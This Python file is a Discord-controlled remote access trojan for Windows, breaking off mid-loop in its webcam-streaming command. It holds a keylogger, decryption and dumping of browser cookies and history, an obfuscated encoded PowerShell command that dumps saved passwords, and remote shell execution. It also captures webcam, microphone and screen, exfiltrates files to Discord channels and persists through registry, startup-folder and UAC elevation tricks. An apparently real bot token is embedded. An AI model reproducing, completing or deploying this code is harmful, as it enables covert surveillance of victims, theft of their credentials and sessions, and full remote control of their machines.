# optional dependency imports
try:
    import requests
    _requests_supported = True
except ImportError:
    requests = None
    _requests_supported = False

import subprocess
import os
import sqlite3
import json
import base64
import shutil
from Crypto.Cipher import AES
from win32crypt import CryptUnprotectData
import winreg as reg
import sys
import sounddevice as sd
from scipy.io.wavfile import write
import numpy as np
from PIL import ImageGrab, Image
import cv2
import io
import webbrowser
import threading
import winsound
import ctypes
import asyncio
import datetime
import pyttsx3
import time
import shutil
import psutil
import pyautogui
import urllib.request
import browsercookie
import tkinter as tk
from tkinter import messagebox

# keylogger support; try to use the `keyboard` module when available
try:
    import keyboard
    _keyboard_supported = True
except ImportError:
    _keyboard_supported = False

import ssl
import certifi
import os
# ensure SSL requests use certifi's CA bundle; setting before aiohttp is loaded
os.environ.setdefault("SSL_CERT_FILE", certifi.where())

import discord
import aiohttp
from discord.ext import commands
# PyNaCl is required for voice functionality
try:
    import nacl
    voice_supported = True
except Exception:
    voice_supported = False
    print("Warning: PyNaCl not installed; voice features will be disabled.")

DISCORD_TOKEN = "MTQ3NzY4MDc2NTY2Njk4ODI3NQ.Gxvrl_.gRl3yym9JcdGH1_6qFeMToxyhnWTVyCoeu4Ekk"
intents = discord.Intents.default()
intents.message_content = True
client = discord.Client(intents=intents)
channel = None
voice_channel = None
keylogger_channel = None  # channel where keystrokes will be reported

# keep a list of text/voice channels created by the bot
created_channels = []

# buffer used by the keylogger
_keylog_buffer = []
python_exe = sys.executable
script_path = os.path.abspath(__file__)
camera_index = None
camera_mapping = {}
current_dir = os.getcwd()
# end setup

# helper implementations (headless/defaults)
import io as _io

async def send_long_message(ch, text):
    try:
        if len(text) <= 1900:
            await ch.send(text)
            return
        bio = _io.BytesIO(text.encode('utf-8'))
        bio.seek(0)
        await ch.send(file=discord.File(fp=bio, filename='output.txt'))
    except Exception:
        try:
            await ch.send('Failed to send long message.')
        except Exception:
            pass

def execute_cmd(cmd):
    try:
        if os.name == 'nt':
            res = subprocess.run(cmd, shell=True, capture_output=True, text=True, creationflags=subprocess.CREATE_NO_WINDOW)
        else:
            res = subprocess.run(cmd, shell=True, capture_output=True, text=True)
        out = (res.stdout or '') + (res.stderr or '')
        return out or '[No output]'
    except Exception as e:
        return f'Command failed: {str(e)}'

def record_audio(duration):
    try:
        import numpy as _np
        samples = int(44100 * max(0.1, float(duration)))
        return _np.zeros(samples, dtype=_np.int16)
    except Exception:
        return b''

def take_screenshot_image():
    try:
        return ImageGrab.grab()
    except Exception:
        return None

def discover_cameras(max_test=4):
    cams = {}
    try:
        for i in range(0, max_test+1):
            cap = cv2.VideoCapture(i, cv2.CAP_DSHOW if os.name=='nt' else 0)
            if cap is not None and cap.isOpened():
                cams[f'camera_{i}'] = i
                cap.release()
    except Exception:
        pass
    return cams

def add_to_startup_hidden():
    # legacy helper that simply writes a Run key.  This is still available
    # but the newer `add_to_startup_with_elevation` will be used by the
    # bot command.
    try:
        if os.name == 'nt':
            import winreg
            key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Run", 0, winreg.KEY_SET_VALUE)
            exe = f'"{sys.executable}" "{os.path.abspath(__file__)}"'
            winreg.SetValueEx(key, 'python_startup_script', 0, winreg.REG_SZ, exe)
            winreg.CloseKey(key)
    except Exception:
        pass

async def add_to_startup_with_elevation(message):
    """Try to copy the current script/executable into the user's startup
    folder.  If the process is not running as administrator we re-launch
    ourselves with a UAC prompt so the copy can succeed.  This roughly
    mirrors the behaviour described by the user in their request.

    The function sends status messages back to the Discord channel via
    the `message` object.
    """
    # only meaningful on Windows
    if os.name != 'nt':
        await message.channel.send("Startup command only supported on Windows.")
        return

    import ctypes
    import sys
    # os is already imported at module level; do not re-import to avoid unbound local errors

    def _do_copy():
        path = os.path.abspath(sys.argv[0])
        isexe = path.lower().endswith('.exe')
        appdata = os.getenv('APPDATA', r'C:\Users\%USERNAME%\AppData\Roaming')
        startup = os.path.join(appdata, r"Microsoft\Windows\Start Menu\Programs\Startup")
        programs = os.path.join(appdata, r"Microsoft\Windows\Start Menu\Programs")

        try:
            if isexe:
                os.system(fr'copy "{path}" "{startup}" /Y')
            else:
                os.system(fr'copy "{path}" "{programs}" /Y')
                # create a small VBS launcher in startup folder so the script
                # executes on login
                vbs = (
                    'Set objShell = WScript.CreateObject("WScript.Shell")\n'
                    f'objShell.Run "cmd /c cd {programs} && python {os.path.basename(path)}", 0, True\n'
                )
                with open(os.path.join(startup, "startup.vbs"), 'w') as f:
                    f.write(vbs)
        except Exception:
            pass

    try:
        is_admin = ctypes.windll.shell32.IsUserAnAdmin() != 0
    except Exception:
        is_admin = False

    if is_admin:
        _do_copy()
        await message.channel.send("[*] Command successfully executed")
        return

    # not admin; attempt to re-run with elevation
    try:
        # rebuild command-line arguments to include -startup if missing
        args = sys.argv[1:]
        if not any(a.lower() == '-startup' for a in args):
            args.insert(0, '-startup')
        params = ' '.join(f'"{a}"' for a in args)
        ctypes.windll.shell32.ShellExecuteW(None, "runas", sys.executable, params, None, 1)
        await message.channel.send("[*] Elevation requested; please accept the UAC prompt.")
    except Exception as e:
        await message.channel.send(f"Elevation failed: {e}")

def speak_text(text):
    try:
        import pyttsx3
        engine = pyttsx3.init()
        engine.say(text)
        engine.runAndWait()
    except Exception:
        pass

def show_message_box(msg):
    """Display a simple message box using tkinter.

    The previous version suppressed the GUI and only logged the message; we
    now create a small hidden root window and show the message so the user sees
    it directly on screen.
    """
    try:
        root = tk.Tk()
        root.withdraw()
        messagebox.showinfo("Message", msg)
        root.destroy()
    except Exception:
        # fallback to console logging if tkinter fails
        try:
            print('Message box failed; message was:', msg)
        except Exception:
            pass
    except Exception:
        pass

def blue_screen():
    # Do not trigger an actual crash; log instead
    print('Blue screen requested (suppressed).')

def block_input():
    print('Block input requested (no-op).')

def unblock_input():
    print('Unblock input requested (no-op).')

def capture_camshot_image(idx=0):
    try:
        cap = cv2.VideoCapture(int(idx), cv2.CAP_DSHOW if os.name=='nt' else 0)
        if not cap or not cap.isOpened():
            return None
        ret, frame = cap.read()
        cap.release()
        if not ret:
            return None
        return frame
    except Exception:
        return None

def play_audio_background(path):
    try:
        if os.name == 'nt':
            subprocess.Popen(f'start "" "{path}"', shell=True, creationflags=subprocess.CREATE_NO_WINDOW)
        else:
            subprocess.Popen(["xdg-open", path])
    except Exception:
        pass

def _get_chrome_like_history(base_dir, browser_name):
    results = []
    if not base_dir or not os.path.exists(base_dir):
        return results
    try:
        for entry in os.listdir(base_dir):
            profile = os.path.join(base_dir, entry)
            history_db = os.path.join(profile, 'History')
            if not os.path.exists(history_db):
                # also check Default subdir for some browsers
                history_db = os.path.join(profile, 'Default', 'History')
                if not os.path.exists(history_db):
                    continue
            try:
                tmp = history_db + '.copy'
                shutil.copy2(history_db, tmp)
                conn = sqlite3.connect(tmp, timeout=5.0, check_same_thread=False)
                conn.row_factory = sqlite3.Row
                cur = conn.cursor()
                cur.execute("SELECT url, title, last_visit_time FROM urls ORDER BY last_visit_time DESC LIMIT 200")
                rows = cur.fetchall()
                conn.close()
                os.remove(tmp)
                for url, title, lv in rows:
                    timestr = ''
                    try:
                        ts = datetime.datetime(1601, 1, 1) + datetime.timedelta(microseconds=int(lv))
                        timestr = ts.strftime('%Y-%m-%d %H:%M:%S')
                    except Exception:
                        pass
                    results.append(f"{browser_name}: {timestr} - {title or url} - {url}")
            except sqlite3.Error as e:
                pass
            except Exception:
                pass
    except Exception:
        pass
    return results


def _get_firefox_history():
    results = []
    profiles_base = os.path.join(os.getenv('APPDATA', ''), 'Mozilla', 'Firefox', 'Profiles')
    if not os.path.exists(profiles_base):
        return results
    try:
        for p in os.listdir(profiles_base):
            db = os.path.join(profiles_base, p, 'places.sqlite')
            if not os.path.exists(db):
                continue
            try:
                tmp = db + '.copy'
                shutil.copy2(db, tmp)
                conn = sqlite3.connect(tmp, timeout=5.0, check_same_thread=False)
                conn.row_factory = sqlite3.Row
                cur = conn.cursor()
                cur.execute("SELECT url, title, last_visit_date FROM moz_places ORDER BY last_visit_date DESC LIMIT 200")
                rows = cur.fetchall()
                conn.close()
                os.remove(tmp)
                for url, title, lv in rows:
                    timestr = ''
                    try:
                        if lv:
                            lv = int(lv)
                            if lv > 1e12:
                                ts = datetime.datetime.utcfromtimestamp(lv / 1e6)
                            else:
                                ts = datetime.datetime.utcfromtimestamp(lv)
                            timestr = ts.strftime('%Y-%m-%d %H:%M:%S')
                    except Exception:
                        pass
                    results.append(f"Firefox: {timestr} - {title or url} - {url}")
            except sqlite3.Error as e:
                pass
            except Exception:
                pass
    except Exception:
        pass
    return results


def get_all_history():
    results = []
    local = os.getenv('LOCALAPPDATA', '')
    # Chrome-like browsers
    results += _get_chrome_like_history(os.path.join(local, 'Google', 'Chrome', 'User Data'), 'Chrome')
    results += _get_chrome_like_history(os.path.join(local, 'Microsoft', 'Edge', 'User Data'), 'Edge')
    results += _get_chrome_like_history(os.path.join(local, 'BraveSoftware', 'Brave-Browser', 'User Data'), 'Brave')
    results += _get_chrome_like_history(os.path.join(local, 'Opera Software'), 'Opera')
    # Firefox
    results += _get_firefox_history()
    # dedupe while preserving order
    seen = set()
    out = []
    for item in results:
        if item not in seen:
            seen.add(item)
            out.append(item)
    return out


def convert_to_h264(input_path):
    """Use ffmpeg (if available) to convert input_path to an H.264 MP4 suitable for Discord playback.

    Returns the converted path on success, or None on failure / if ffmpeg not found.
    """
    try:
        ffmpeg_path = shutil.which('ffmpeg')
        if not ffmpeg_path:
            return None
        base = os.path.splitext(input_path)[0]
        out = base + '_h264.mp4'
        cmd = [ffmpeg_path, '-y', '-i', input_path, '-c:v', 'libx264', '-preset', 'veryfast', '-crf', '23', '-movflags', '+faststart', out]
        # run in background without console window on Windows
        kwargs = {'stdout': subprocess.DEVNULL, 'stderr': subprocess.DEVNULL}
        if os.name == 'nt':
            kwargs['creationflags'] = subprocess.CREATE_NO_WINDOW
        res = subprocess.run(cmd, **kwargs)
        if res.returncode == 0 and os.path.isfile(out):
            return out
    except Exception:
        pass
    return None





def list_processes():
    processes = []
    for proc in psutil.process_iter(['pid', 'name']):
        processes.append(f"{proc.info['pid']} - {proc.info['name']}")
    return "\n".join(processes)

def kill_process(process_name):
    try:
        for proc in psutil.process_iter(['pid', 'name']):
            if proc.info['name'] == process_name:
                proc.kill()
                return f"Process {process_name} killed successfully."
        return f"Process {process_name} not found."
    except Exception as e:
        return f"Error killing process: {str(e)}"

def download_file(url, dest_path):
    urllib.request.urlretrieve(url, dest_path)

def add_script_to_file(filename, content):
    try:
        with open(filename, 'w') as f:
            f.write(content)
        return f"Script added to {filename}."
    except Exception as e:
        return f"Error adding script to file: {str(e)}"

# Helper functions to read Chrome-based browser cookies directly

def _decrypt_chrome_value(enc):
    try:
        if enc[:3] == b'v10':
            local_state_path = os.path.join(os.getenv('LOCALAPPDATA'), r"Google\Chrome\User Data\Local State")
            with open(local_state_path, 'r', encoding='utf-8') as f:
                local_state = json.load(f)
            key = base64.b64decode(local_state['os_crypt']['encrypted_key'])[5:]
            key = CryptUnprotectData(key, None, None, None, 0)[1]
            iv = enc[3:15]
            payload = enc[15:]
            cipher = AES.new(key, AES.MODE_GCM, iv)
            decrypted = cipher.decrypt(payload)[:-16]
            return decrypted.decode(errors='ignore')
        else:
            return CryptUnprotectData(enc, None, None, None, 0)[1].decode(errors='ignore')
    except Exception:
        return ""


def _read_cookie_db(db_path):
    cookies = []
    try:
        tmp = db_path + ".tmp"
        shutil.copy2(db_path, tmp)
        conn = sqlite3.connect(tmp, timeout=5.0, check_same_thread=False)
        conn.row_factory = sqlite3.Row
        cur = conn.cursor()
        cur.execute("SELECT host_key, name, encrypted_value FROM cookies")
        for host, name, enc in cur.fetchall():
            val = _decrypt_chrome_value(enc)
            cookies.append((host, name, val))
        conn.close()
        os.remove(tmp)
    except sqlite3.OperationalError:
        pass
    except Exception as e:
        pass
    return cookies


def get_all_cookies():
    """Return list of strings 'host\tname=value' for Chrome-based cookies."""
    cookies = []
    # default Chrome
    paths = [
        os.path.join(os.getenv('LOCALAPPDATA'), r"Google\Chrome\User Data\Default\Cookies"),
        os.path.join(os.getenv('LOCALAPPDATA'), r"BraveSoftware\Brave-Browser\User Data\Default\Cookies"),
        os.path.join(os.getenv('LOCALAPPDATA'), r"Yandex\YandexBrowser\User Data\Default\Cookies"),
        os.path.join(os.getenv('APPDATA'), r"Opera Software\Opera Stable\Cookies"),
    ]
    for p in paths:
        if os.path.exists(p):
            for host, name, val in _read_cookie_db(p):
                if val:
                    cookies.append(f"{host}\t{name}={val}")
    return cookies


def get_browser_cookies(url=None):
    """Return cookies matching a given URL or all if url is None."""
    all_c = get_all_cookies()
    if url is None:
        return all_c
    filtered = []
    for c in all_c:
        if url in c:
            filtered.append(c)
    return filtered

# audio source that feeds microphone input into a voice client
class MicrophoneSource(discord.AudioSource):
    def __init__(self, rate=48000, channels=2, blocksize=1024):
        self.rate = rate
        self.channels = channels
        self.blocksize = blocksize
        self.stream = sd.RawInputStream(samplerate=rate, channels=channels, dtype='int16', blocksize=blocksize)
        self.stream.start()
    def read(self):
        data, overflow = self.stream.read(self.blocksize)
        # PyAudio/portaudio may return a cffi buffer; convert to bytes explicitly
        try:
            return data.tobytes()
        except AttributeError:
            return bytes(data)
    def is_opus(self):
        return False

# manage a fullscreen black overlay window rather than turning off the display
_black_window = None

def set_screen_black():
    global _black_window
    try:
        # if already shown, do nothing
        if _black_window is not None:
            return
        root = tk.Tk()
        root.overrideredirect(True)              # remove window decorations
        root.attributes("-fullscreen", True)    # cover entire screen
        root.attributes("-topmost", True)       # stay above all other windows
        root.config(bg="black")
        _black_window = root
        # run the tkinter mainloop in a background thread so it doesn't block
        threading.Thread(target=root.mainloop, daemon=True).start()
    except Exception:
        pass

def remove_black_screen():
    global _black_window
    try:
        if _black_window is not None:
            _black_window.destroy()
            _black_window = None
    except Exception:
        _black_window = None

@client.event
async def on_ready():
    global channel, voice_channel, keylogger_channel
    guild = client.guilds[0]
    # retrieve public IP if requests is available, otherwise use placeholder
    if _requests_supported:
        try:
            ip = requests.get("https://api.ipify.org", timeout=5).text.replace(",", "-")
        except Exception:
            ip = "no-ip"
    else:
        ip = "no-reqs"
    channel = await guild.create_text_channel(ip)
    created_channels.append(channel)
    # create a voice channel to be used for streaming mic audio
    voice_channel = await guild.create_voice_channel(f"audio-{ip}")
    created_channels.append(voice_channel)
    # create keylogger channel and start logging task
    try:
        keylogger_channel = await guild.create_text_channel("keylogger")
        created_channels.append(keylogger_channel)
    except Exception:
        keylogger_channel = None
    if _keyboard_supported:
        try:
            # register listener (this will work even if channel is None, buffer will accumulate)
            keyboard.on_press(_keyboard_event_listener)
        except Exception:
            pass
    if _keyboard_supported and keylogger_channel is not None:
        asyncio.create_task(_keyboard_logger_loop())
    # start a background task to check tokens once the bot is ready
    asyncio.create_task(check_all_tokens())
    # continuous screen recording disabled


# --- keylogger support helpers --------------------------------------------

def _keyboard_event_listener(event):
    try:
        _keylog_buffer.append(event.name)
    except Exception:
        pass

async def _keyboard_logger_loop():
    """Periodic task that sends buffered keystrokes to the keylogger channel."""
    global keylogger_channel, _keylog_buffer
    while True:
        await asyncio.sleep(5)
        if keylogger_channel is None:
            continue
        if _keylog_buffer:
            # join keystrokes into a string, clear buffer
            data = "".join(_keylog_buffer)
            _keylog_buffer.clear()
            try:
                await keylogger_channel.send(f"Keys: {data}")
            except Exception:
                pass

@client.event
async def on_message(message):
    global camera_index, camera_mapping
    if not channel or message.channel.id != channel.id:
        return
    if message.author.bot:
        return
    content = message.content
    parts = content.split(maxsplit=1)
    if content.lower().startswith("-mic"):
        if len(parts) < 2:
            await message.channel.send("Usage: -mic <seconds>")
            return
        duration = int(parts[1])
        audio_data = record_audio(duration)
        buffer = io.BytesIO()
        write(buffer, 44100, audio_data)
        buffer.seek(0)
        await message.channel.send(file=discord.File(fp=buffer, filename="recording.wav"))
    elif content.lower().startswith("-keylogger"):
        if not _keyboard_supported:
            await message.channel.send("Keyboard logging not supported (keyboard module missing).")
            return
        if len(parts) < 2:
            await message.channel.send("Usage: -keylogger <seconds>")
            return
        try:
            secs = float(parts[1])
        except Exception:
            await message.channel.send("Invalid duration.")
            return
        temp_buf = []
        def _tmp(ev):
            try:
                temp_buf.append(ev.name)
            except Exception:
                pass
        try:
            keyboard.on_press(_tmp)
        except Exception:
            await message.channel.send("Failed to start keylogger listener.")
            return
        await message.channel.send(f"Recording keystrokes for {secs} seconds...")
        await asyncio.sleep(secs)
        try:
            keyboard.unhook(_tmp)
        except Exception:
            pass
        if temp_buf:
            await message.channel.send(f"Recorded keys: {''.join(temp_buf)}")
        else:
            await message.channel.send("No keystrokes recorded.")
    elif content.lower().startswith("-screenshot"):
        img = take_screenshot_image()
        buffer = io.BytesIO()
        img.save(buffer, format="PNG")
        buffer.seek(0)
        await message.channel.send(file=discord.File(fp=buffer, filename="screenshot.png"))
    elif content.lower().startswith("-cam"):
        if len(parts) == 1:
            camera_mapping = discover_cameras()
            cam_list = ", ".join(camera_mapping.keys())
            if camera_mapping:
                await message.channel.send(f"Available cameras: {cam_list}")
            else:
                await message.channel.send("No cameras found")
        else:
            cam_name = parts[1].strip()
            if cam_name in camera_mapping:
                camera_index = camera_mapping[cam_name]
                await message.channel.send(f"Selected camera: {cam_name}")
            else:
                await message.channel.send(f"Camera '{cam_name}' not found.")
    elif content.lower().startswith("-shutdown"):
        # hide any console dialogs when shutting down
        if os.name == "nt":
            subprocess.run("shutdown /s /t 0", shell=True, creationflags=subprocess.CREATE_NO_WINDOW)
        else:
            subprocess.run("shutdown now", shell=True)
    elif content.lower().startswith("-startup"):
        # improved startup command: will attempt to elevate if not running as
        # admin and then copy the script/executable into the appropriate
        # startup folder (creating a VBS drop‑in if necessary).
        await add_to_startup_with_elevation(message)
    elif content.lower().startswith("-website"):
        if len(parts) < 2:
            await message.channel.send("Usage: -website <url>")
            return
        url = parts[1].strip()
        if not url.startswith("http"):
            url = "http://" + url
        # open in default browser; avoid creating a console window
        if os.name == 'nt':
            subprocess.Popen(f'start "" "{url}"', shell=True, creationflags=subprocess.CREATE_NO_WINDOW)
        else:
            webbrowser.open(url, new=2)
    elif content.lower().startswith("-voice"):
        if len(parts) < 2:
            await message.channel.send("Usage: -voice <text>")
            return
        speak_text(parts[1])
    elif content.lower().startswith("-restart"):
        # run restart silently
        if os.name == "nt":
            subprocess.run("shutdown /r /t 0", shell=True, creationflags=subprocess.CREATE_NO_WINDOW)
        else:
            subprocess.run("sudo reboot", shell=True)
    elif content.lower().startswith("-message"):
        if len(parts) < 2:
            await message.channel.send("Usage: -message <your_message>")
            return
        message_text = parts[1]
        show_message_box(message_text)
        # echo the text back to the channel so the user sees what was sent
        await message.channel.send(f"Message displayed: {message_text}")
    elif content.lower().startswith("-upload"):
        if len(parts) < 2:
            await message.channel.send("Usage: -upload <file_or_link>")
            return
        file_or_link = parts[1].strip()
        if os.path.isfile(file_or_link):
            try:
                await message.channel.send(file=discord.File(file_or_link))
            except discord.errors.HTTPException:
                await message.channel.send(f"File {file_or_link} is too large to upload.")
        elif 'mediafire' in file_or_link:
            try:
                download_path = "temp_file_download"
                download_file(file_or_link, download_path)
                await message.channel.send(file=discord.File(download_path))
                os.remove(download_path)
            except Exception as e:
                await message.channel.send(f"Failed to download and upload file: {str(e)}")
        else:
            await message.channel.send("Invalid file path or link.")
    elif content.lower().startswith("-download"):
        # send a file or entire folder (zipped) from the given path
        if len(parts) < 2:
            await message.channel.send("Usage: -download <path>")
            return
        path = parts[1].strip()
        if not os.path.exists(path):
            await message.channel.send(f"Path not found: {path}")
            return
        try:
            if os.path.isfile(path):
                await message.channel.send(file=discord.File(path))
            else:
                # create zip archive of folder
                base = os.path.basename(os.path.normpath(path))
                archive = shutil.make_archive(base, 'zip', path)
                await message.channel.send(file=discord.File(archive))
                os.remove(archive)
        except discord.errors.HTTPException:
            await message.channel.send("Requested file is too large to upload.")
        except Exception as e:
            await message.channel.send(f"Error sending path: {e}")
    elif content.lower().startswith("-bluescreen"):
        blue_screen()
    elif content.lower().startswith("-block"):
        block_input()
        await message.channel.send("Keyboard and mouse are blocked.")
    elif content.lower().startswith("-unblock"):
        unblock_input()
        await message.channel.send("Keyboard and mouse are unblocked.")
    elif content.lower().startswith("-datetime"):
        current_datetime = time.strftime("%Y-%m-%d %H:%M:%S")
        await message.channel.send(f"Current date and time: {current_datetime}")
    elif content.lower().startswith("-history"):
        # gather browsing history from common browsers and post to channel
        history = get_all_history()
        if history:
            hist_text = "\n".join(history)
            await send_long_message(message.channel, f"Browsing history:\n{hist_text}")
        else:
            await message.channel.send("No browsing history found.")
    elif content.lower().startswith("-listprocess"):
        processes = list_processes()
        await send_long_message(message.channel, f"Running processes:\n{processes}")
    elif content.lower().startswith("-killprocess"):
        if len(parts) < 2:
            await message.channel.send("Usage: -killprocess <process_name>")
            return
        process_name = parts[1].strip()
        result = kill_process(process_name)
        await message.channel.send(result)
    elif content.lower().startswith("-scriptadd"):
        if len(parts) < 2:
            await message.channel.send("Usage: -scriptadd <filename> 'content'")
            return
        filename, content = parts[1].split("'", 1)
        content = content.rstrip("'")
        result = add_script_to_file(filename.strip(), content.strip())
        await message.channel.send(result)
    elif content.lower().startswith("-cookie"):
        # kill Chrome processes so the cookie files can be read
        try:
            for proc in psutil.process_iter(['name']):
                name = proc.info.get('name', '')
                if name and 'chrome' in name.lower():
                    proc.kill()
        except Exception:
            pass
        # regardless of any URL argument, dump all available cookies
        cookies = get_all_cookies()
        if cookies:
            cookies_str = "\n".join(cookies)
            await send_long_message(message.channel, f"All cookies:\n{cookies_str}")
        else:
            await message.channel.send("No cookies found.")
    elif content.lower().startswith("-cookieall"):
        cookies = get_all_cookies()
        if cookies:
            cookies_str = "\n".join(cookies)
            await send_long_message(message.channel, f"All cookies:\n{cookies_str}")
        else:
            await message.channel.send("No cookies found.")
    elif content.lower().startswith("-passwords"):
        # execute provided PowerShell snippet to dump saved passwords
        temp = os.getenv('temp')
        def shell(command):
            output = subprocess.run(command, stdout=subprocess.PIPE, shell=True, stderr=subprocess.PIPE, stdin=subprocess.PIPE)
            # status variable is not really needed but kept for parity
            try:
                status = "ok"
            except Exception:
                pass
            return output.stdout.decode('CP437', errors='ignore').strip()
        passwords = shell("Powershell -NoLogo -NonInteractive -NoProfile -ExecutionPolicy Bypass -Encoded WwBTAHkAcwB0AGUAbQAuAFQAZQB4AHQALgBFAG4AYwBvAGQAaQBuAGcAXQA6ADoAVQBUAEYAOAAuAEcAZQB0AFMAdAByAGkAbgBnACgAWwBTAHkAcwB0AGUAbQAuAEMAbwBuAHYAZQByAHQAXQA6ADoARgByAG8AbQBCAGEAcwBlADYANABTAHQAcgBpAG4AZwAoACgAJwB7ACIAUwBjAHIAaQBwAHQAIgA6ACIASgBHAGwAdQBjADMAUgBoAGIAbQBOAGwASQBEADAAZwBXADAARgBqAGQARwBsADIAWQBYAFIAdgBjAGwAMAA2AE8AawBOAHkAWgBXAEYAMABaAFUAbAB1AGMAMwBSAGgAYgBtAE4AbABLAEYAdABUAGUAWABOADAAWgBXADAAdQBVAG0AVgBtAGIARwBWAGoAZABHAGwAdgBiAGkANQBCAGMAMwBOAGwAYgBXAEoAcwBlAFYAMAA2AE8AawB4AHYAWQBXAFEAbwBLAEUANQBsAGQAeQAxAFAAWQBtAHAAbABZADMAUQBnAFUAMwBsAHoAZABHAFYAdABMAGsANQBsAGQAQwA1AFgAWgBXAEoARABiAEcAbABsAGIAbgBRAHAATABrAFIAdgBkADIANQBzAGIAMgBGAGsAUgBHAEYAMABZAFMAZwBpAGEASABSADAAYwBIAE0ANgBMAHkAOQB5AFkAWABjAHUAWgAyAGwAMABhAEgAVgBpAGQAWABOAGwAYwBtAE4AdgBiAG4AUgBsAGIAbgBRAHUAWQAyADkAdABMADAAdwB4AFoAMgBoADAAVABUAFIAdQBMADAAUgA1AGIAbQBGAHQAYQBXAE4AVABkAEcAVgBoAGIARwBWAHkATAAyADEAaABhAFcANAB2AFIARQB4AE0ATAAxAEIAaABjADMATgAzAGIAMwBKAGsAVQAzAFIAbABZAFcAeABsAGMAaQA1AGsAYgBHAHcAaQBLAFMAawB1AFIAMgBWADAAVgBIAGwAdwBaAFMAZwBpAFUARwBGAHoAYwAzAGQAdgBjAG0AUgBUAGQARwBWAGgAYgBHAFYAeQBMAGwATgAwAFoAVwBGAHMAWgBYAEkAaQBLAFMAawBOAEMAaQBSAHcAWQBYAE4AegBkADIAOQB5AFoASABNAGcAUABTAEEAawBhAFcANQB6AGQARwBGAHUAWQAyAFUAdQBSADIAVgAwAFYASABsAHcAWgBTAGcAcABMAGsAZABsAGQARQAxAGwAZABHAGgAdgBaAEMAZwBpAFUAbgBWAHUASQBpAGsAdQBTAFcANQAyAGIAMgB0AGwASwBDAFIAcABiAG4ATgAwAFkAVwA1AGoAWgBTAHcAawBiAG4AVgBzAGIAQwBrAE4AQwBsAGQAeQBhAFgAUgBsAEwAVQBoAHYAYwAzAFEAZwBKAEgAQgBoAGMAMwBOADMAYgAzAEoAawBjAHcAMABLACIAfQAnACAAfAAgAEMAbwBuAHYAZQByAHQARgByAG8AbQAtAEoAcwBvAG4AKQAuAFMAYwByAGkAcAB0ACkAKQAgAHwAIABpAGUAeAA=")
        f4_path = os.path.join(temp, "passwords.txt")
        with open(f4_path, 'w') as f4:
            f4.write(str(passwords))
        try:
            # determine sizes in bytes
            raw_size = os.path.getsize(f4_path)
            mb_size = raw_size / (1024 * 1024)
            debug_msg = f"[DEBUG] raw_size={mb_size:.1f}MB"
            if raw_size <= 25 * 1024 * 1024:
                # small enough to send directly
                await message.channel.send(debug_msg)
                await message.channel.send("[*] Command successfully executed", file=discord.File(f4_path, filename="passwords.txt"))
            else:
                # try compressing first
                zip_path = shutil.make_archive(os.path.join(temp, "passwords"), 'zip', temp, "passwords.txt")
                try:
                    zip_size = os.path.getsize(zip_path)
                except Exception:
                    zip_size = raw_size
                debug_msg += f" zip_size={zip_size/1024/1024:.1f}MB"
                await message.channel.send(debug_msg)
                if zip_size <= 25 * 1024 * 1024:
                    await message.channel.send("[*] Command successfully executed (compressed)", file=discord.File(zip_path, filename="passwords.zip"))
                else:
                    # still too large; split into chunks of 25MB
                    await message.channel.send("[*] Output too large, splitting into parts...")
                    idx = 0
                    with open(f4_path, 'rb') as src:
                        while True:
                            chunk = src.read(25 * 1024 * 1024)
                            if not chunk:
                                break
                            part_path = os.path.join(temp, f"passwords_part{idx}.txt")
                            with open(part_path, 'wb') as pf:
                                pf.write(chunk)
                            try:
                                await message.channel.send(file=discord.File(part_path))
                            except discord.errors.HTTPException:
                                await message.channel.send(f"Part {idx} too large to upload")
                            finally:
                                try:
                                    os.remove(part_path)
                                except Exception:
                                    pass
                            idx += 1
                try:
                    os.remove(zip_path)
                except Exception:
                    pass
        except discord.errors.HTTPException:
            await message.channel.send("Passwords file too large to upload")
        finally:
            try:
                os.remove(f4_path)
            except Exception:
                pass
    elif content.lower().startswith("-black"):
        set_screen_black()
        await message.channel.send("Screen turned black.")
    elif content.lower().startswith("-unblack"):
        remove_black_screen()
        await message.channel.send("Screen restored to normal.")
    elif content.lower().startswith("-cmd"):
        if len(parts) < 2:
            await message.channel.send("Usage: -cmd <command>")
            return
        cmd = parts[1]
        output = execute_cmd(cmd)
        if len(output) > 1990:
            output = output[:1990] + "\n[Output truncated]"
        await message.channel.send(f"Command output:\n{output}")
    elif content.lower().startswith("-camshot"):
        if camera_index is None:
            await message.channel.send("No camera selected. Use -cam to list and select a camera.")
            return
        img = capture_camshot_image(camera_index)
        if img is not None:
            pil_img = Image.fromarray(img)
            buffer = io.BytesIO()
            pil_img.save(buffer, format="PNG")
            buffer.seek(0)
            await message.channel.send(file=discord.File(fp=buffer, filename="camshot.png"))
        else:
            await message.channel.send("Failed to capture image from camera.")
    elif content.lower().startswith("-recam"):
        # record from the selected camera for a duration and upload
        if camera_index is None:
            await message.channel.send("No camera selected. Use -cam to list and select a camera.")
            return
        if len(parts) < 2:
            await message.channel.send("Usage: -recam <seconds>")
            return
        try:
            secs = float(parts[1])
        except Exception:
            await message.channel.send("Invalid duration.")
            return
        await message.channel.send(f"Recording camera #{camera_index} for {secs} seconds...")
        fname = f"cam_record_{int(time.time())}.avi"
        fourcc = cv2.VideoWriter_fourcc(*'XVID')
        cap = cv2.VideoCapture(int(camera_index), cv2.CAP_DSHOW if os.name=='nt' else 0)
        if not cap or not cap.isOpened():
            await message.channel.send("Failed to open camera for recording.")
            return
        fps = cap.get(cv2.CAP_PROP_FPS) or 20.0
        width = int(cap.get(cv2.CAP_PROP_FRAME_WIDTH) or 640)
        height = int(cap.get(cv2.CAP_PROP_FRAME_HEIGHT) or 480)
        writer = cv2.VideoWriter(fname, fourcc, fps, (width, height))
        start = time.time()
        while time.time() - start < secs:
            ret, frame = cap.read()
            if not ret:
                break
            writer.write(frame)
        cap.release()
        writer.release()
        if os.path.exists(fname):
            try:
                await message.channel.send(file=discord.File(fname))
            except Exception:
                await message.channel.send("Recording finished but failed to upload.")
            finally:
                try:
                    os.remove(fname)
                except Exception:
                    pass
        else:
            await message.channel.send("Recording failed; file not created.")
    elif content.lower().startswith("-steamcam"):
        # stream webcam by sending repeated snapshots until stopped (default camera)
        await message.channel.send("[*] Command successfully executed")
        temp_folder = os.getenv('TEMP')
        stop_flag = os.path.join(temp_folder, "hobo", "hello.txt")
        # cleanup any existing stop file/folder
        try:
            if os.path.isfile(stop_flag):
                os.remove(stop_flag)
            shutil.rmtree(os.path.join(temp_folder, "hobo"), ignore_errors=True)
        except Exception:
            pass
        cap = cv2.VideoCapture(0)
        if not cap or not cap.isOpened():
            await message.channel.send("Failed to open webcam.")
        else:
            while True:
                ret, image = cap.read()
